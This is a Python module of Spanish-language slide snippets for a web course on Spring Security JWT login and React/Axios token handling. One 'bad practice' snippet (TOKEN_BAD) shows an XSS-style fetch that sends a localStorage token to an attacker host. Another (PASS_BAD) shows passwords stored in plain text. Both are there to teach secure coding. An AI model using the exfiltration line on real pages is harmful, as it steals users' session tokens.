"""Fragmentos de código de la Unidad 4 (Web II).

Todos salen del proyecto de demostración verificado (Spring Boot 4.2.0, Spring Security 7.2.0,
React 19.3, Vite 8.4, Axios 1.21): 8 pruebas JUnit en verde y un recorrido Playwright
navegador -> React -> API. En las diapositivas solo cambian saltos de línea y comentarios.
"""

FILTER_CHAIN = """@Bean
SecurityFilterChain api(HttpSecurity http) throws Exception {
    http
        .cors(Customizer.withDefaults())
        .csrf(csrf -> csrf.disable())        // API sin cookies
        .sessionManagement(s -> s
            .sessionCreationPolicy(SessionCreationPolicy.STATELESS))
        .authorizeHttpRequests(auth -> auth
            .requestMatchers(HttpMethod.POST, "/api/auth/login").permitAll()
            .requestMatchers(HttpMethod.GET, "/api/libros/**")
                .hasAnyRole("USER", "ADMIN")
            .requestMatchers("/api/libros/**").hasRole("ADMIN")
            .anyRequest().authenticated())
        .oauth2ResourceServer(rs -> rs.jwt(Customizer.withDefaults()));
    return http.build();
}"""

USER_DETAILS = """@Service
public class JpaUserDetailsService implements UserDetailsService {
    private final UsuarioRepository repo;
    public JpaUserDetailsService(UsuarioRepository repo) { this.repo = repo; }

    @Override
    public UserDetails loadUserByUsername(String email) {
        return repo.findByEmail(email)
            .map(u -> User.withUsername(u.getEmail())
                .password(u.getPasswordHash())   // {bcrypt}$2a$10$...
                .roles(u.getRol())               // "ADMIN" -> ROLE_ADMIN
                .build())
            .orElseThrow(() -> new UsernameNotFoundException(email));
    }
}"""

PASS_BAD = """// U1: al arrancar copia la BD a memoria
manager.createUser(User.withUsername(u.getEmail())
    .password(encoder.encode(u.getPassword()))
    .roles(u.getRol()).build());
// la BD guarda la contraseña en texto plano"""

PASS_GOOD = """@Bean PasswordEncoder passwordEncoder() {
  return PasswordEncoderFactories
      .createDelegatingPasswordEncoder();
}
// al registrar se guarda solo el hash:
repo.save(new Usuario(email, encoder.encode(pass), "USER"));"""

LOGIN = """@PostMapping("/login")
public TokenResponse login(@RequestBody LoginRequest req) {
    Authentication auth = authManager.authenticate(UsernamePasswordAuthenticationToken
        .unauthenticated(req.email(), req.password()));    // 401 si falla
    List<String> roles = rolesDe(auth);                    // ["ADMIN"]
    JwtClaimsSet claims = JwtClaimsSet.builder()
        .subject(auth.getName())
        .issuedAt(Instant.now())
        .expiresAt(Instant.now().plusSeconds(900))          // 15 minutos
        .claim("roles", roles).build();
    JwsHeader header = JwsHeader.with(MacAlgorithm.HS256).build();
    String token = encoder.encode(JwtEncoderParameters.from(header, claims)).getTokenValue();
    return new TokenResponse(token, roles);
}"""

JWT_VALIDA = """@Bean
JwtDecoder jwtDecoder(SecretKey key) {
    return NimbusJwtDecoder.withSecretKey(key).build();   // firma + exp
}

@Bean
JwtAuthenticationConverter jwtAuthenticationConverter() {
    JwtGrantedAuthoritiesConverter roles = new JwtGrantedAuthoritiesConverter();
    roles.setAuthoritiesClaimName("roles");   // lee el claim "roles"
    roles.setAuthorityPrefix("ROLE_");        // "ADMIN" -> ROLE_ADMIN
    JwtAuthenticationConverter converter = new JwtAuthenticationConverter();
    converter.setJwtGrantedAuthoritiesConverter(roles);
    return converter;
}"""

AXIOS = """let token = null;   // en memoria
export const setToken = (t) => { token = t; };
export const api = axios.create({ baseURL: "http://localhost:8080/api" });

api.interceptors.request.use((config) => {
  if (token) config.headers.Authorization = `Bearer ${token}`;
  return config;
});

api.interceptors.response.use((res) => res, (error) => {
  if (error.response?.status === 401) {
    setToken(null);
    window.dispatchEvent(new Event("sesion-expirada"));
  }
  return Promise.reject(error);
});"""

AUTH_CTX = """const AuthContext = createContext(null);

export function AuthProvider({ children }) {
  const [usuario, setUsuario] = useState(null);

  async function login(email, password) {
    const { data } = await api.post("/auth/login", { email, password });
    setToken(data.token);
    setUsuario({ email, roles: data.roles });
  }
  function logout() { setToken(null); setUsuario(null); }

  return <AuthContext value={{ usuario, login, logout }}>{children}</AuthContext>;
}
export const useAuth = () => use(AuthContext);"""

TOKEN_BAD = """// cualquier script de la página lo lee
localStorage.setItem("token", data.token);

// un XSS basta para robarlo:
fetch("https://atacante.cl/?t=" +
  localStorage.getItem("token"));"""

TOKEN_GOOD = """let token = null;   // solo en memoria
setToken(data.token);

// al recargar se pierde: se vuelve a
// iniciar sesión (o se renueva con una
// cookie HttpOnly en producción)"""

USE_LIBROS = """export function useLibros() {
  const [libros, setLibros] = useState([]);
  const [cargando, setCargando] = useState(true);
  const [error, setError] = useState(null);

  useEffect(() => {
    const ctrl = new AbortController();
    api.get("/libros", { signal: ctrl.signal })
      .then((res) => setLibros(res.data))
      .catch((e) => { if (!axios.isCancel(e)) setError(e.response?.status ?? "red"); })
      .finally(() => setCargando(false));
    return () => ctrl.abort();
  }, []);

  async function eliminar(id) {
    await api.delete(`/libros/${id}`);
    setLibros((actual) => actual.filter((l) => l.id !== id));
  }
  return { libros, cargando, error, eliminar };
}"""
